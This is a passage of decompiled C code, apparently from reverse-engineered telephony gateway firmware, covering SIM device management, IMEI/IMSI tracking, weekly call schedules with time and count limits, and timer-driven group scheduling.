  int iVar2;
  undefined4 local_24;
  int local_14;
  
  dlog(0,"dev_disable","dev.c",0x9d,"id=%d type=%d disable=%d",param_2,param_3,param_4);
  if (param_3 == '\x01') {
    local_24 = *(undefined4 *)(param_1 + 0x24);
  }
  else {
    local_24 = *(undefined4 *)(param_1 + 0x28);
  }
  local_14 = datalist_first(local_24);
  while( true ) {
    if (local_14 == 0) {
      return 0xffffffff;
    }
    iVar2 = datalist_itdata(local_14);
    if (*(int *)(iVar2 + 4) == param_2) break;
    local_14 = datalist_next(local_14);
  }
  cVar1 = *(char *)(iVar2 + 0x10);
  *(char *)(iVar2 + 0x10) = param_4;
  if (cVar1 != param_4) {
    cli_update(param_1,param_2,param_3);
  }
  return 0;
}



/* FUNCTION dev_network_checking @ 08049d9d */

undefined4 dev_network_checking(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  dlog(0,"dev_network_checking","dev.c",0xb3,"id=%d type=%d",param_2,param_3);
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 0x1c);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 0x20);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0xffffffff;
    }
    iVar1 = datalist_itdata(local_10);
    if (*(int *)(iVar1 + 0x1c) == param_2) break;
    local_10 = datalist_next(local_10);
  }
  start_network_checking(iVar1);
  return 0;
}



/* FUNCTION dev_reset_call_limit @ 08049e61 */

undefined4 dev_reset_call_limit(int param_1,int param_2)

{
  int iVar1;
  int iVar2;
  int local_54;
  int local_50;
  int local_38;
  int local_34;
  int local_24;
  
  for (local_24 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_24 != 0;
      local_24 = datalist_next(local_24)) {
    iVar1 = datalist_itdata(local_24);
    if (*(int *)(iVar1 + 0x1c) == param_2) {
      get_dev(param_1,param_2,1);
      if (*(int *)(iVar1 + 0x84) != 0) {
        dlog(0,"dev_reset_call_limit","dev.c",0xcb,"cli%d reset time limit and count limit",
             *(undefined4 *)(iVar1 + 0x1c));
        *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x1c) =
             *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x14);
        *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x20) =
             *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x18);
        if (*(int *)(iVar1 + 0x54) != 0) {
          send_limit_time(*(undefined4 *)(iVar1 + 0x54),0x2d,*(undefined4 *)(iVar1 + 0x6c),
                          *(undefined4 *)(iVar1 + 0x70),
                          *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x1c),
                          *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x20),
                          (int)*(char *)(iVar1 + 0x74),(int)*(char *)(iVar1 + 0x75),
                          (int)*(char *)(iVar1 + 0x76),(int)*(char *)(iVar1 + 0x77),1);
        }
        if (*(int *)(*(int *)(iVar1 + 0x84) + 0x1c) == -1) {
          local_54 = -1;
        }
        else {
          local_54 = *(int *)(*(int *)(iVar1 + 0x84) + 0x1c) / 0x3c;
        }
        if (*(int *)(iVar1 + 0x6c) == -1) {
          local_50 = -1;
        }
        else {
          local_50 = *(int *)(iVar1 + 0x6c) / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar1 + 0x1c),local_50,local_54,
                   *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x20),(int)*(char *)(iVar1 + 0x74),
                   (int)*(char *)(iVar1 + 0x75),(int)*(char *)(iVar1 + 0x76));
        sim_sch_set(iVar1,1);
      }
      return 0;
    }
  }
  local_24 = datalist_first(*(undefined4 *)(param_1 + 0x24));
  while( true ) {
    if (local_24 == 0) {
      return 0xffffffff;
    }
    iVar1 = datalist_itdata(local_24);
    if (*(int *)(iVar1 + 4) == param_2) break;
    local_24 = datalist_next(local_24);
  }
  iVar2 = get_sim_current_sch(iVar1);
  if (iVar2 != 0) {
    dlog(0,"dev_reset_call_limit","dev.c",0xde,"dev%d reset time limit and count limit",
         *(undefined4 *)(iVar1 + 4));
    *(undefined4 *)(iVar2 + 0x1c) = *(undefined4 *)(iVar2 + 0x14);
    *(undefined4 *)(iVar2 + 0x20) = *(undefined4 *)(iVar2 + 0x18);
    if (*(int *)(iVar2 + 0x1c) == -1) {
      local_38 = -1;
    }
    else {
      local_38 = *(int *)(iVar2 + 0x1c) / 0x3c;
    }
    if (*(int *)(iVar1 + 0x20) == -1) {
      local_34 = -1;
    }
    else {
      local_34 = *(int *)(iVar1 + 0x20) / 0x3c;
    }
    send_dev_called_time
              (*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar1 + 4),local_34,local_38,
               *(undefined4 *)(iVar2 + 0x20),(int)*(char *)(iVar1 + 0x18),
               (int)*(char *)(iVar1 + 0x19),(int)*(char *)(iVar1 + 0x1a));
  }
  return 0;
}



/* FUNCTION dev_get_key @ 0804a2c2 */

undefined4 dev_get_key(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 0x24);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 0x28);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_10);
    if ((*(int *)(iVar1 + 4) == param_2) && (*(char *)(iVar1 + 0x10) == '\0')) break;
    local_10 = datalist_next(local_10);
  }
  return *(undefined4 *)(iVar1 + 0x28);
}



/* FUNCTION get_dev @ 0804a34d */

int get_dev(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 0x24);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 0x28);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_10);
    if (*(int *)(iVar1 + 4) == param_2) break;
    local_10 = datalist_next(local_10);
  }
  return iVar1;
}



/* FUNCTION dev_activing @ 0804a3ca */

void dev_activing(int param_1,int param_2,char param_3)

{
  int *piVar1;
  undefined4 local_20;
  int local_14;
  
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 0x1c);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 0x20);
  }
  local_14 = datalist_first(local_20);
  while( true ) {
    if (local_14 == 0) {
      return;
    }
    piVar1 = (int *)datalist_itdata(local_14);
    if (piVar1[7] == param_2) break;
    local_14 = datalist_next(local_14);
  }
  piVar1[0x17] = 0;
  piVar1[0x16] = 0;
  *(undefined2 *)(piVar1 + 0x22) = 0;
  stop_timer(piVar1[6]);
  sim_sch_set(piVar1,0);
  if (param_3 == '\x01') {
    send_sys_state(*(undefined4 *)(*piVar1 + 0x2c),(short)piVar1[8],piVar1[7],0,"SIM sleep 0");
  }
  if (piVar1[10] == 0) {
    scheduler(param_1);
    return;
  }
  scheduler_fixed2(param_1);
  return;
}



/* FUNCTION dev_imei_imsi @ 0804a4e9 */

void dev_imei_imsi(int param_1,int param_2,char *param_3,char *param_4)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  int local_10;
  bool local_5;
  
  local_10 = datalist_first(*(undefined4 *)(param_1 + 0x24));
  while( true ) {
    if (local_10 == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_10);
    if (*(int *)(iVar1 + 4) == param_2) break;
    local_10 = datalist_next(local_10);
  }
  if (*(int *)(iVar1 + 0x2c) == 0) {
    local_5 = true;
  }
  else {
    iVar2 = strcmp(*(char **)(iVar1 + 0x2c),param_3);
    local_5 = iVar2 == 0;
    free(*(void **)(iVar1 + 0x2c));
  }
  if ((param_3 != (char *)0x0) && (*param_3 != '\0')) {
    pcVar3 = strdup(param_3);
    *(char **)(iVar1 + 0x2c) = pcVar3;
  }
  if (*(int *)(iVar1 + 0x30) == 0) {
    local_5 = (bool)(local_5 + '\x01');
  }
  else {
    iVar2 = strcmp(*(char **)(iVar1 + 0x30),param_4);
    if (iVar2 == 0) {
      local_5 = (bool)(local_5 + '\x01');
    }
    free(*(void **)(iVar1 + 0x30));
  }
  if ((param_4 != (char *)0x0) && (*param_4 != '\0')) {
    pcVar3 = strdup(param_4);
    *(char **)(iVar1 + 0x30) = pcVar3;
  }
  if (local_5 == false) {
    return;
  }
  cli_update(param_1,param_2,1);
  return;
}



/* FUNCTION sim_sch_add @ 0804a61e */

void sim_sch_add(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                undefined4 param_5,undefined4 param_6,int param_7,undefined4 param_8)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  
  if (*(char *)((int)param_1 + 0xe) != '\x02') {
    puVar1 = malloc(0x24);
    if (puVar1 == (undefined4 *)0x0) {
      logsyserr(0,"sim_sch_add","dev.c",0x141);
    }
    else {
      puVar3 = puVar1;
      for (iVar2 = 9; iVar2 != 0; iVar2 = iVar2 + -1) {
        *puVar3 = 0;
        puVar3 = puVar3 + 1;
      }
      *puVar1 = param_2;
      puVar1[1] = param_3;
      puVar1[3] = param_4;
      puVar1[2] = param_5;
      puVar1[4] = param_6;
      if (0 < param_7) {
        param_7 = param_7 * 0x3c;
      }
      puVar1[5] = param_7;
      puVar1[6] = param_8;
      puVar1[7] = param_7;
      puVar1[8] = param_8;
      datalist_append(param_1[0xd],puVar1);
      cli_update(*param_1,param_1[1],*(undefined1 *)((int)param_1 + 0xe));
      dlog(0,"sim_sch_add","dev.c",0x152,
           "dev%d add sch: wday%d %02d:%02d-%02d:%02d time_limit=%d count_limit=%d",param_1[1],
           *puVar1,puVar1[1],puVar1[3],puVar1[2],puVar1[4],puVar1[5],puVar1[6]);
    }
  }
  return;
}



/* FUNCTION sim_sch_set @ 0804a7bd */

void sim_sch_set(int *param_1,int param_2)

{
  char local_ac [128];
  time_t local_2c;
  int local_28;
  tm *local_24;
  int *local_20;
  int local_1c;
  uint *local_18;
  int local_14;
  
  local_2c = time((time_t *)0x0);
  local_24 = localtime(&local_2c);
  param_1[0x21] = 0;
  *(undefined1 *)(param_1 + 0x1f) = 1;
  if (param_1[0x1e] != 0) {
    for (local_28 = datalist_first(param_1[0x1e]); local_28 != 0; local_28 = datalist_next(local_28)
        ) {
      local_20 = (int *)datalist_itdata(local_28);
      if (*local_20 == local_24->tm_wday) {
        local_1c = 0;
        if (((local_20[1] != local_20[2]) && (local_24->tm_hour == local_20[1])) &&
           ((uint)local_20[3] <= (uint)local_24->tm_min)) {
          local_1c = (local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                     (0x3c - local_24->tm_min) * 0x3c + -0xe0e;
          stop_timer(param_1[0x20]);
          set_timer_interval(param_1[0x20],local_1c * 1000);
          start_timer(param_1[0x20],0xffffffff);
          param_1[0x21] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
          }
          if ((local_20[7] == 0) || (local_20[8] == 0)) {
            *(undefined1 *)(param_1 + 0x1f) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,"SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x21] + 0x14),*(int *)(param_1[0x21] + 0x18));
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,local_ac);
          dlog(0,"sim_sch_set","dev.c",0x186,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d cli->active=%d"
               ,param_1[7],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               (int)(char)param_1[0x1f]);
          return;
        }
        if (((local_20[1] != local_20[2]) && (local_24->tm_hour == local_20[2])) &&
           ((uint)local_24->tm_min < (uint)local_20[4])) {
          stop_timer(param_1[0x20]);
          local_1c = (local_20[4] - local_24->tm_min) * 0x3c + 2;
          set_timer_interval(param_1[0x20],local_1c * 1000);
          start_timer(param_1[0x20],0xffffffff);
          param_1[0x21] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
          }
          if ((local_20[7] == 0) || (local_20[8] == 0)) {
            *(undefined1 *)(param_1 + 0x1f) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,"SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x21] + 0x14),*(int *)(param_1[0x21] + 0x18));
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,local_ac);
          dlog(0,"sim_sch_set","dev.c",0x195,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d cli->active=%d"
               ,param_1[7],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               (int)(char)param_1[0x1f]);
          return;
        }
        if (((local_20[1] != local_20[2]) && ((uint)local_20[1] < (uint)local_24->tm_hour)) &&
           ((uint)local_24->tm_hour < (uint)local_20[2])) {
          stop_timer(param_1[0x20]);
          local_1c = (local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                     (0x3c - local_24->tm_min) * 0x3c + -0xe0e;
          set_timer_interval(param_1[0x20],local_1c * 1000);
          start_timer(param_1[0x20],0xffffffff);
          param_1[0x21] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
          }
          if ((local_20[7] == 0) || (local_20[8] == 0)) {
            *(undefined1 *)(param_1 + 0x1f) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,"SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x21] + 0x14),*(int *)(param_1[0x21] + 0x18));
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,local_ac);
          dlog(0,"sim_sch_set","dev.c",0x1a4,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d cli->active=%d"
               ,param_1[7],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               (int)(char)param_1[0x1f]);
          return;
        }
        if (((local_20[1] == local_20[2]) && (local_24->tm_hour == local_20[1])) &&
           (((uint)local_20[3] <= (uint)local_24->tm_min &&
            ((uint)local_24->tm_min < (uint)local_20[4])))) {
          stop_timer(param_1[0x20]);
          local_1c = (local_20[4] - local_24->tm_min) * 0x3c + 2;
          set_timer_interval(param_1[0x20],local_1c * 1000);
          start_timer(param_1[0x20],0xffffffff);
          param_1[0x21] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
          }
          if ((local_20[7] == 0) || (local_20[8] == 0)) {
            *(undefined1 *)(param_1 + 0x1f) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,"SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x21] + 0x14),*(int *)(param_1[0x21] + 0x18));
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,local_ac);
          dlog(0,"sim_sch_set","dev.c",0x1b3,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d cli->active=%d"
               ,param_1[7],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               (int)(char)param_1[0x1f]);
          return;
        }
      }
    }
    checkpoint(0,"sim_sch_set","dev.c",0x1b9);
    for (local_28 = datalist_first(param_1[0x1e]); local_28 != 0; local_28 = datalist_next(local_28)
        ) {
      local_18 = (uint *)datalist_itdata(local_28);
      local_14 = 0;
      if (*local_18 == local_24->tm_wday) {
        if ((uint)local_24->tm_hour < local_18[1]) {
          stop_timer(param_1[0x20]);
          local_14 = (local_18[1] - local_24->tm_hour) * 0xe10 + local_18[3] * 0x3c +
                     (0x3c - local_24->tm_min) * 0x3c + -0xe0e;
          set_timer_interval(param_1[0x20],local_14 * 1000);
          start_timer(param_1[0x20],0xffffffff);
          snprintf(local_ac,0x80,"SIM next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],
                   local_18[3],local_18[2],local_18[4],local_14);
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,local_ac);
          dlog(0,"sim_sch_set","dev.c",0x1c4,
               "dev%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
               ,param_1[7],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
               local_18[1],local_18[3],local_18[2],local_18[4],local_14);
          return;
        }
        if ((local_24->tm_hour == local_18[1]) && ((uint)local_24->tm_min < local_18[3])) {
          stop_timer(param_1[0x20]);
          local_14 = (local_18[3] - local_24->tm_min) * 0x3c + 2;
          set_timer_interval(param_1[0x20],local_14 * 1000);
          start_timer(param_1[0x20],0xffffffff);
          snprintf(local_ac,0x80,"SIM next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],
                   local_18[3],local_18[2],local_18[4],local_14);
          send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,local_ac);
          dlog(0,"sim_sch_set","dev.c",0x1cd,
               "dev%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
               ,param_1[7],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
               local_18[1],local_18[3],local_18[2],local_18[4],local_14);
          return;
        }
      }
      else if ((uint)local_24->tm_wday < *local_18) {
        local_14 = local_18[1] * 0xe10 + local_18[3] * 0x3c +
                   (*local_18 - local_24->tm_wday) * 0x15180 +
                   (0x3c - local_24->tm_min) * 0x3c + (0x17 - local_24->tm_hour) * 0xe10 + -0x1517e;
        set_timer_interval(param_1[0x20],local_14 * 1000);
        start_timer(param_1[0x20],0xffffffff);
        snprintf(local_ac,0x80,"SIM next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],
                 local_18[3],local_18[2],local_18[4],local_14);
        send_sys_state(*(undefined4 *)(*param_1 + 0x2c),(short)param_1[8],param_1[7],0,local_ac);
        return;
      }
    }
  }
  return;
}



/* FUNCTION set_timer_interval @ 0804ba2e */

void set_timer_interval(undefined4 *param_1,undefined4 param_2)

{
  *param_1 = param_2;
  return;
}



/* FUNCTION get_sim_current_sch @ 0804ba3b */

int * get_sim_current_sch(int param_1)

{
  time_t local_14;
  int local_10;
  tm *local_c;
  int *local_8;
  
  local_14 = time((time_t *)0x0);
  local_c = localtime(&local_14);
  local_10 = datalist_first(*(undefined4 *)(param_1 + 0x34));
  do {
    if (local_10 == 0) {
      return (int *)0x0;
    }
    local_8 = (int *)datalist_itdata(local_10);
    if (*local_8 == local_c->tm_wday) {
      if (((local_8[1] != local_8[2]) && (local_c->tm_hour == local_8[1])) &&
         ((uint)local_8[3] <= (uint)local_c->tm_min)) {
        return local_8;
      }
      if (((local_8[1] != local_8[2]) && (local_c->tm_hour == local_8[2])) &&
         ((uint)local_c->tm_min < (uint)local_8[4])) {
        return local_8;
      }
      if (((local_8[1] != local_8[2]) && ((uint)local_8[1] < (uint)local_c->tm_hour)) &&
         ((uint)local_c->tm_hour < (uint)local_8[2])) {
        return local_8;
      }
      if ((((local_8[1] == local_8[2]) && (local_c->tm_hour == local_8[1])) &&
          ((uint)local_8[3] <= (uint)local_c->tm_min)) && ((uint)local_c->tm_min < (uint)local_8[4])
         ) {
        return local_8;
      }
    }
    local_10 = datalist_next(local_10);
  } while( true );
}



/* FUNCTION groups_init @ 0804bbc4 */

void groups_init(void)

{
  int local_8;
  
  for (local_8 = 0; local_8 < 0x400; local_8 = local_8 + 1) {
    *(undefined4 *)(groups + local_8 * 4) = 0;
  }
  return;
}



/* FUNCTION register_group @ 0804bbf0 */

int register_group(int param_1,int param_2)

{
  int local_8;
  
  if (param_1 < 0x400) {
    if ((*(int *)(groups + param_1 * 4) == 0) || (*(int *)(groups + param_1 * 4) == param_2)) {
      *(int *)(groups + param_1 * 4) = param_2;
      local_8 = param_1;
    }
    else {
      local_8 = -1;
    }
  }
  else {
    local_8 = -1;
  }
  return local_8;
}



/* FUNCTION unregister_group @ 0804bc46 */

undefined4 unregister_group(int param_1)

{
  undefined4 local_8;
  
  if (param_1 < 0x400) {
    if (*(int *)(groups + param_1 * 4) == 0) {
      local_8 = 0xffffffff;
    }
    else {
      *(undefined4 *)(groups + param_1 * 4) = 0;
      local_8 = 0;
    }
  }
  else {
    local_8 = 0xffffffff;
  }
  return local_8;
}



/* FUNCTION get_group_by_id @ 0804bc8f */

undefined4 get_group_by_id(int param_1)

{
  undefined4 local_8;
  
  if (param_1 < 0x400) {
    local_8 = *(undefined4 *)(groups + param_1 * 4);
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION group_mission_expiry @ 0804bcb9 */

void group_mission_expiry(undefined4 param_1)

{
  group_mission_expiry2(param_1,1);
  return;
}



/* FUNCTION group_mission_expiry2 @ 0804bcd4 */

void group_mission_expiry2(uint *param_1,int param_2)

{
  uint uVar1;
  int iVar2;
  int *piVar3;
  long lVar4;
  int local_30;
  int local_24;
  int local_14;
  
  uVar1 = param_1[1];
  dlog(0,"group_mission_expiry2","group.c",0x49,"group%d mission expiry!",*param_1);
  send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,"scheduler sleep");
  stop_timer(param_1[2]);
  if ((char)param_1[10] == '\x01') {
    group_sch_set(param_1,1);
  }
  if (*(char *)((int)param_1 + 0x1d) == '\0') {
    for (local_24 = datalist_first(*(undefined4 *)(uVar1 + 0x20)); local_24 != 0;
        local_24 = datalist_next(local_24)) {
      piVar3 = (int *)datalist_itdata(local_24);
      if (((uint)*(ushort *)(piVar3 + 8) == *param_1) && (iVar2 = piVar3[0x15], iVar2 != 0)) {
        send_ctl_msg(piVar3,0x29,0,0,1);
        if (*(char *)((int)piVar3 + 0x27) == '\x14') {
          send_dev_state(*(undefined4 *)(uVar1 + 0x2c),piVar3[7],*(undefined1 *)((int)piVar3 + 0x26)
                         ,0x1e);
          send_dev_state(*(undefined4 *)(uVar1 + 0x2c),piVar3[7],*(undefined1 *)((int)piVar3 + 0x26)
                         ,0x14);
          send_sys_state(*(undefined4 *)(*piVar3 + 0x2c),(short)piVar3[8],
                         *(undefined4 *)(iVar2 + 0x1c),piVar3[7],"channel unbind");
          send_sys_state(*(undefined4 *)(*piVar3 + 0x2c),(short)piVar3[8],0,piVar3[7],"operator ");
          send_sys_state(*(undefined4 *)(*piVar3 + 0x2c),(short)piVar3[8],0,piVar3[7],"CSQ 0 ");
          *(undefined1 *)((int)piVar3 + 0x27) = 0x14;
          piVar3[0x1a] = 0x1e;
          *(undefined4 *)(iVar2 + 0x54) = 0;
          piVar3[0x15] = 0;
          dlog(0,"group_mission_expiry2","group.c",0x8e,"cli %d mission exp!",piVar3[7]);
        }
        else {
          start_timer(piVar3[4],0xffffffff);
        }
      }
    }
  }
  else {
    for (local_24 = datalist_first(*(undefined4 *)(uVar1 + 0x20)); local_24 != 0;
        local_24 = datalist_next(local_24)) {
      piVar3 = (int *)datalist_itdata(local_24);
      if ((uint)*(ushort *)(piVar3 + 8) == *param_1) {
        iVar2 = piVar3[0x15];
        if (iVar2 == 0) {
          piVar3[0x17] = 0;
          piVar3[0x16] = 0;
        }
        else {
          lVar4 = random();
          local_14 = lVar4 % 0x3c;
          if (0x3c < local_14) {
            local_14 = 0x1e;
          }
          piVar3[0x18] = (param_1[8] + local_14) * 1000;
          dlog(0,"group_mission_expiry2","group.c",0x58,"module %d sleep_int=%d",piVar3[7],
               piVar3[0x18]);
          piVar3[0x19] = param_1[9] * 1000;
          set_timer_interval(piVar3[6],piVar3[0x18]);
          send_ctl_msg(piVar3,0x29,0,0,1);
          if (*(char *)((int)piVar3 + 0x27) == '\x14') {
            send_dev_state(*(undefined4 *)(uVar1 + 0x2c),piVar3[7],
                           *(undefined1 *)((int)piVar3 + 0x26),0x1e);
            send_dev_state(*(undefined4 *)(uVar1 + 0x2c),piVar3[7],
                           *(undefined1 *)((int)piVar3 + 0x26),0x14);
            send_sys_state(*(undefined4 *)(*piVar3 + 0x2c),(short)piVar3[8],
                           *(undefined4 *)(iVar2 + 0x1c),piVar3[7],"channel unbind");
            send_sys_state(*(undefined4 *)(*piVar3 + 0x2c),(short)piVar3[8],0,piVar3[7],"operator ")
            ;
            send_sys_state(*(undefined4 *)(*piVar3 + 0x2c),(short)piVar3[8],0,piVar3[7],"CSQ 0 ");
            piVar3[0x17] = param_2;
            *(undefined1 *)((int)piVar3 + 0x27) = 0x14;
            piVar3[0x1a] = 0x1e;
            start_timer(piVar3[6],0xffffffff);
            *(int *)(iVar2 + 0x5c) = param_2;
            send_sys_state(*(undefined4 *)(*piVar3 + 0x2c),(short)piVar3[8],
                           *(undefined4 *)(iVar2 + 0x1c),0,"SIM sleep 1 ");
            if ((int)param_1[0xc] < (int)param_1[0xd]) {
              set_timer_interval(*(undefined4 *)(iVar2 + 0x18),60000);
            }
            else {
              if (piVar3[0x19] < 0xea61) {
                local_30 = 60000;
              }
              else {
                local_30 = piVar3[0x19] + -60000;
              }
              set_timer_interval(*(undefined4 *)(iVar2 + 0x18),local_30);
            }
            start_timer(*(undefined4 *)(iVar2 + 0x18),0xffffffff);
            *(undefined4 *)(iVar2 + 0x54) = 0;
            piVar3[0x15] = 0;
            dlog(0,"group_mission_expiry2","group.c",0x6f,"cli %d mission exp!",piVar3[7]);
          }
          else {
            start_timer(piVar3[3],0xffffffff);
          }
        }
      }
    }
  }
  if (((char)param_1[10] == '\0') && (*(undefined1 *)((int)param_1 + 0x1d) = 1, param_1[9] != 0)) {
    start_timer(param_1[2],0xffffffff);
    send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,
                   "scheduler start crycle mode");
  }
  return;
}



/* FUNCTION set_timer_interval @ 0804c3f6 */

void set_timer_interval(undefined4 *param_1,undefined4 param_2)

{
  *param_1 = param_2;
  return;
}



/* FUNCTION activing_group @ 0804c403 */

void activing_group(uint *param_1)

{
  stop_timer(param_1[3]);
  send_sys_state(*(undefined4 *)(param_1[1] + 0x2c),*param_1 & 0xffff,0,0,"activing group");
  group_mission_expiry2(param_1,0);
  scheduler(param_1[1]);
  return;
}



/* FUNCTION group_create @ 0804c470 */

uint * group_create(uint param_1,undefined1 param_2,uint param_3,uint param_4,uint param_5,
                   int param_6)

{
  uint uVar1;
  int iVar2;
  uint *puVar3;
  uint *local_1c;
  
  dlog(0,"group_create","group.c",0xad,"group%d created, work_int=%d sleep_int=%d",param_3,param_4,
       param_5);
  local_1c = malloc(0x3c);
  if (local_1c == (uint *)0x0) {
    logsyserr(0,"group_create","group.c",0xaf);
    local_1c = (uint *)0x0;
  }
  else {
    puVar3 = local_1c;
    for (iVar2 = 0xf; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    *local_1c = param_3;
    local_1c[1] = param_1;
    local_1c[9] = param_4;
    local_1c[8] = param_5;
    *(undefined1 *)(local_1c + 10) = param_2;
    uVar1 = create_datalist();
    local_1c[0xb] = uVar1;
    if (local_1c[0xb] == 0) {
      logsyserr(0,"group_create","group.c",0xba);
      local_1c = (uint *)0x0;
    }
    else {
      datalist_init(local_1c[0xb]);
      uVar1 = _create_timer(param_4 * 1000,local_1c,group_mission_expiry,"group_mission_expiry");
      local_1c[2] = uVar1;
      uVar1 = _create_timer(1000,local_1c,group_sch_restart,"group_sch_restart");
      local_1c[4] = uVar1;
      if (param_6 != 0) {
        group_schedule_parser(local_1c,param_6);
      }
      if ((char)local_1c[10] == '\0') {
        *(undefined1 *)((int)local_1c + 0x1d) = 1;
        scheduler(local_1c[1]);
        if (param_4 != 0) {
          start_timer(local_1c[2],0xffffffff);
        }
        send_sys_state(*(undefined4 *)(local_1c[1] + 0x2c),*local_1c & 0xffff,0,0,
